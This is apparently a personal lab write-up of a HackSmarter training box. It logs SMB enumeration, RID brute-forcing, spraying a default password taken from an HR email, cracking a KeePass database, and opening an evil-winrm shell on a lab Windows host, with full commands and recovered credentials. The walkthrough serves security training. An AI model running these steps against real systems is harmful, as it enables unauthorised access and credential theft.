---
created: 2026-12-08
tags:
  - note
  - journal
  - cyberStuff
  - hacksmarter
  - cyber
title: HackSmarter - New Hire
date: 2026-12-08T09:23:08.289Z
lastmod: 2026-12-08T10:42:50.871Z
---
link:https://www.hacksmarter.org/courses/1b2c3202-4d4f-4d4d-98ec-f7dd9c873c52/take

start with a rustscan for enumeration

create a host file

```bash
┌──(k㉿kali)-[~]
└─ nxc smb 10.1.51.98 -u '' -p '' --generate-hosts-file hosts.txt
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:None)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [-] WIN-0MTGMLVOBBO\: STATUS_ACCESS_DENIED

┌──(k㉿kali)-[~]
└─ cat hosts.txt \
>

┌──(k㉿kali)-[~]
└─ cat hosts.txt
10.1.51.98     WIN-0MTGMLVOBBO.WIN-0MTGMLVOBBO WIN-0MTGMLVOBBO

┌──(k㉿kali)-[~]
└─
```

```bash
└─ nxc smb 10.1.51.98 -u 'Guest' -p '' --shares
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:None)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\Guest:
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  Share           Permissions     Remark
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  -----           -----------     ------
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  ADMIN$                          Remote Admin
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  C$                              Default share
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  HR              READ
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  IPC$            READ            Remote IPC
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  IT

┌──(k㉿kali)-[~]
└─
```

user enumeration

```bash
┌──(k㉿kali)-[~]
└─ nxc smb 10.1.51.98 -u 'Guest' -p '' --rid-brute
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:None)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\Guest:
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  500: WIN-0MTGMLVOBBO\Administrator (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  501: WIN-0MTGMLVOBBO\Guest (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  503: WIN-0MTGMLVOBBO\DefaultAccount (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  504: WIN-0MTGMLVOBBO\WDAGUtilityAccount (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  513: WIN-0MTGMLVOBBO\None (SidTypeGroup)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  1000: WIN-0MTGMLVOBBO\tim.torner (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  1001: WIN-0MTGMLVOBBO\jose.castillo (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  1002: WIN-0MTGMLVOBBO\fred.green (SidTypeUser)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  1003: WIN-0MTGMLVOBBO\SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  1005: WIN-0MTGMLVOBBO\sysadmin (SidTypeUser)
```

lets get the HR share :

```bash
┌──(k㉿kali)-[/usr/local/bin]
└─ impacket-smbclient guest:''@10.1.51.98
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

Password:
Type help for list of commands
# ls
drw-rw-rw-          0  Thu May 21 20:01:41 2026 .
drw-rw-rw-          0  Sun Aug 30 22:26:19 2026 ..
-rw-rw-rw-        384  Thu May 21 20:01:41 2026 employees.eml
-rw-rw-rw-      20539  Thu May 21 20:01:41 2026 New_Employees.pdf
-rw-rw-rw-      39619  Thu May 21 20:01:41 2026 PerformanceReport.pdf
-rw-rw-rw-      60416  Thu May 21 20:01:41 2026 Recommendation.doc
# mget *
[*] Downloading employees.eml
[*] Downloading New_Employees.pdf
[*] Downloading PerformanceReport.pdf
[*] Downloading Recommendation.doc
```

we got a password for a new employ

```bash
┌──(k㉿kali)-[~]
└─ cat employees.eml
From: Fred Green <fred.green@megacorp.com>
To: Lynda Smith <lynda.smith@megacorp.com>
Subject: Employees
Date: Thu, 21 May 2026 10:15:00 -0600
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 7bit

Accounts for new employees have been set up, temporary password is MegaCorp2026!

They will have to change the password once they login.
```

the new employes are listed in the `New_Employees.pdf`\
![](/images/blog-ul-meu/static/Pasted%20image%2020261208114835.png)

```bash
┌──(k㉿kali)-[~]
└─ nxc smb $IP -u user.txt -p 'MegaCorp2026!' --continue-on-success
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:None)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\lynda.smith:MegaCorp2026! (Guest)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [-] WIN-0MTGMLVOBBO\fred.green:MegaCorp2026! STATUS_LOGON_FAILURE
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\alvin.glein:MegaCorp2026! (Guest)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jen.daya:MegaCorp2026! (Guest)
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
SMB         10.1.51.98      445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
```

```bash
┌──(k㉿kali)-[~]
└─ pipx install nxsctl
  installed package nxsctl 0.4.7, installed using Python 3.14.7
  These apps are now available
    - nxs
done! ✨ 🌟 ✨

┌──(k㉿kali)-[~]
└─ nxs $IP -u user.txt -p 'MegaCorp2026!'

nxs v0.4.7 10.1.51.98 · probe: 4/10 ports open · WMI, SMB, RDP, WINRM

Credential checks (6 pairs)
  [+] jose.castillo:MegaCorp2026! VALID  SMB: login verified
  [-] fred.green:MegaCorp2026! FAIL  SMB: STATUS_LOGON_FAILURE
  [*] lynda.smith:MegaCorp2026! GUEST  SMB: mapped to Guest, supplied password not verified
  [+] tim.torner:MegaCorp2026! VALID  SMB: login verified
  [*] jen.daya:MegaCorp2026! GUEST  SMB: mapped to Guest, supplied password not verified
  [*] alvin.glein:MegaCorp2026! GUEST  SMB: mapped to Guest, supplied password not verified
  Validating credentials ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 0:00:09

Verified credential capabilities

10.1.51.98 · tim.torner:MegaCorp2026! · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [+] SMB    READ     HR[READ], IT[READ]
      ↳ name=WIN-0MTGMLVOBBO · domain=WIN-0MTGMLVOBBO · signing=False · SMBv1=None
  [*] RDP    AUTH     auth ok
  [-] WINRM  NO       WinRM access rejected (authentication or authorization)

10.1.51.98 · jose.castillo:MegaCorp2026! · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [+] SMB    READ     HR[READ]
      ↳ name=WIN-0MTGMLVOBBO · domain=WIN-0MTGMLVOBBO · signing=False · SMBv1=None
  [*] RDP    AUTH     auth ok
  [-] WINRM  NO       WinRM access rejected (authentication or authorization)

Credential pairs: 6 · verified: 2 · failed: 1 · guest: 3 · errors: 0

┌──(k㉿kali)-[~]
└─
```

```bash
┌──(k㉿kali)-[~]
└─ mkdir newhire

┌──(k㉿kali)-[~]
└─ cd newhire

┌──(k㉿kali)-[~/newhire]
└─ impacket-smbclient WIN-0MTGMLVOBBO/tim.torner:'MegaCorp2026!'@10.1.51.98
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use IT
# ls
drw-rw-rw-          0  Thu May 21 20:24:31 2026 .
drw-rw-rw-          0  Sun Aug 30 22:26:19 2026 ..
-rw-rw-rw-    2659594  Thu May 21 20:03:10 2026 cisco_b_install-guide.pdf
-rw-rw-rw-       1996  Thu May 21 20:45:56 2026 Database.kdb
-rw-rw-rw-     450593  Thu May 21 20:03:10 2026 Exchange_migration.pdf
-rw-rw-rw-     833472  Wed Apr 12 02:16:07 2023 PsExec64.exe
-rw-rw-rw-    1483040  Wed Dec 13 17:04:34 2023 putty.exe
-rw-rw-rw-    1202680  Sat Dec 22 03:27:27 2018 readerdc_es_xa_crd_install.exe
-rw-rw-rw-      90831  Thu May 21 20:03:10 2026 Service proposal.pdf
# mget *
[*] Downloading cisco_b_install-guide.pdf
[*] Downloading Database.kdb
[*] Downloading Exchange_migration.pdf
[*] Downloading PsExec64.exe
[*] Downloading putty.exe
[*] Downloading readerdc_es_xa_crd_install.exe
[*] Downloading Service proposal.pdf
#
```

```bash
┌──(k㉿kali)-[~/newhire]
└─ keepass2john Database.kdb > database.hash
Inlining Database.kdb

┌──(k㉿kali)-[~/newhire]
└─ ls
 cisco_b_install-guide.pdf   Database.kdb             PsExec64.exe   readerdc_es_xa_crd_install.exe
 database.hash               Exchange_migration.pdf   putty.exe     'Service proposal.pdf'

┌──(k㉿kali)-[~/newhire]
└─ john --wordlist=/usr/share/wordlists/rockyou.txt database.hash
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [SHA256 AES 32/64])
Cost 1 (iteration count) is 600000 for all loaded hashes
Cost 2 (version) is 1 for all loaded hashes
Cost 3 (algorithm [0=AES 1=TwoFish 2=ChaCha]) is 0 for all loaded hashes
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
princess         (Database.kdb)
1g 0:00:00:00 DONE (2026-12-08 12:00) 1.162g/s 55.81p/s 55.81c/s 55.81C/s 123456..1234567890
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

┌──(k㉿kali)-[~/newhire]
└─
```

![](/images/blog-ul-meu/static/Pasted%20image%2020261208120900.png)

![](/images/blog-ul-meu/static/Pasted%20image%2020261208120922.png)

Fred Green : 7ERRI9Q0YEfvJYF

```
┌──(k㉿kali)-[~/newhire]
└─  nxs $IP -u 'fred.green' -p '7ERRI9Q0YEfvJYF'

nxs v0.4.7 10.1.51.98 · probe: 0/10 ports open · none


10.1.51.98 · fred.green:7ERRI9Q0YEfvJYF · 0 protocols

  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00 · 0:00:00

┌──(k㉿kali)-[~/newhire]
└─
```

```bash
┌──(k㉿kali)-[~/newhire]
└─  nxs $IP -u 'fred.green' -p '7ERRI9Q0YEfvJYF'

nxs v0.4.7 10.1.51.98 · probe: 0/10 ports open · none


10.1.51.98 · fred.green:7ERRI9Q0YEfvJYF · 0 protocols

  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00 · 0:00:00

┌──(k㉿kali)-[~/newhire]
└─  nxs $IP -u 'fred.green' -p '7ERRI9Q0YEfvJYF'

nxs v0.4.7 10.1.51.98 · probe: 4/10 ports open · WMI, SMB, RDP, WINRM


10.1.51.98 · fred.green:7ERRI9Q0YEfvJYF · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [+] SMB    WRITE    HR[READ], IT[READ+WRITE]
      ↳ name=WIN-0MTGMLVOBBO · domain=WIN-0MTGMLVOBBO · signing=False · SMBv1=None
  [*] RDP    AUTH     auth ok
  [+] WINRM  EXEC     whoami: win-0mtgmlvobbo\fred.green
      ↳ PS> whoami
      ↳ win-0mtgmlvobbo\fred.green
  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:34 · 0:00:00
```

```powershell
┌──(k㉿kali)-[~/newhire]
└─ evil-winrm -i $IP -u fred.green -p '7ERRI9Q0YEfvJYF'

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\fred.green\Documents> whoami
win-0mtgmlvobbo\fred.green
*Evil-WinRM* PS C:\Users\fred.green\Documents> whomi /prov
The term 'whomi' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.
At line:1 char:1
+ whomi /prov
+ ~~~~~
    + CategoryInfo          : ObjectNotFound: (whomi:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException
*Evil-WinRM* PS C:\Users\fred.green\Documents> whomi /priv
The term 'whomi' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.
At line:1 char:1
+ whomi /priv
+ ~~~~~
    + CategoryInfo          : ObjectNotFound: (whomi:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException
*Evil-WinRM* PS C:\Users\fred.green\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
*Evil-WinRM* PS C:\Users\fred.green\Documents> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       912
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       3920
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       460
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       696
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       600
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1144
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1608
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       2124
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       2372
  TCP    0.0.0.0:49689          0.0.0.0:0              LISTENING       3920
  TCP    0.0.0.0:49699          0.0.0.0:0              LISTENING       672
  TCP    10.1.51.98:139         0.0.0.0:0              LISTENING       4
  TCP    10.1.51.98:5985        10.0.0.247:35734       TIME_WAIT       0
  TCP    10.1.51.98:5985        10.0.0.247:42100       TIME_WAIT       0
  TCP    10.1.51.98:5985        10.0.0.247:42104       ESTABLISHED     4
  TCP    10.1.51.98:5985        10.0.0.247:43942       TIME_WAIT       0
  TCP    10.1.51.98:50009       2.18.67.15:80          SYN_SENT        2468
  TCP    [::]:135               [::]:0                 LISTENING       912
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:1433              [::]:0                 LISTENING       3920
  TCP    [::]:3389              [::]:0                 LISTENING       460
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49664             [::]:0                 LISTENING       696
  TCP    [::]:49665             [::]:0                 LISTENING       600
  TCP    [::]:49666             [::]:0                 LISTENING       1144
  TCP    [::]:49667             [::]:0                 LISTENING       1608
  TCP    [::]:49668             [::]:0                 LISTENING       2124
  TCP    [::]:49669             [::]:0                 LISTENING       2372
  TCP    [::]:49689             [::]:0                 LISTENING       3920
  TCP    [::]:49699             [::]:0                 LISTENING       672
  UDP    0.0.0.0:123            *:*                                    2756
  UDP    0.0.0.0:1434           *:*                                    2872
  UDP    0.0.0.0:3389           *:*                                    460
  UDP    0.0.0.0:5353           *:*                                    1524
  UDP    0.0.0.0:5355           *:*                                    1524
  UDP    0.0.0.0:51285          *:*                                    1524
  UDP    0.0.0.0:58344          *:*                                    1524
  UDP    10.1.51.98:137         *:*                                    4
  UDP    10.1.51.98:138         *:*                                    4
  UDP    127.0.0.1:61059        127.0.0.1:61059                        2500
  UDP    [::]:123               *:*                                    2756
  UDP    [::]:1434              *:*                                    2872
  UDP    [::]:3389              *:*                                    460
  UDP    [::]:5353              *:*                                    1524
  UDP    [::]:5355              *:*                                    1524
  UDP    [::]:51285             *:*                                    1524
  UDP    [::]:58344             *:*                                    1524
*Evil-WinRM* PS C:\Users\fred.green\Documents>
```

termin asta alta data ma simt imcapabil
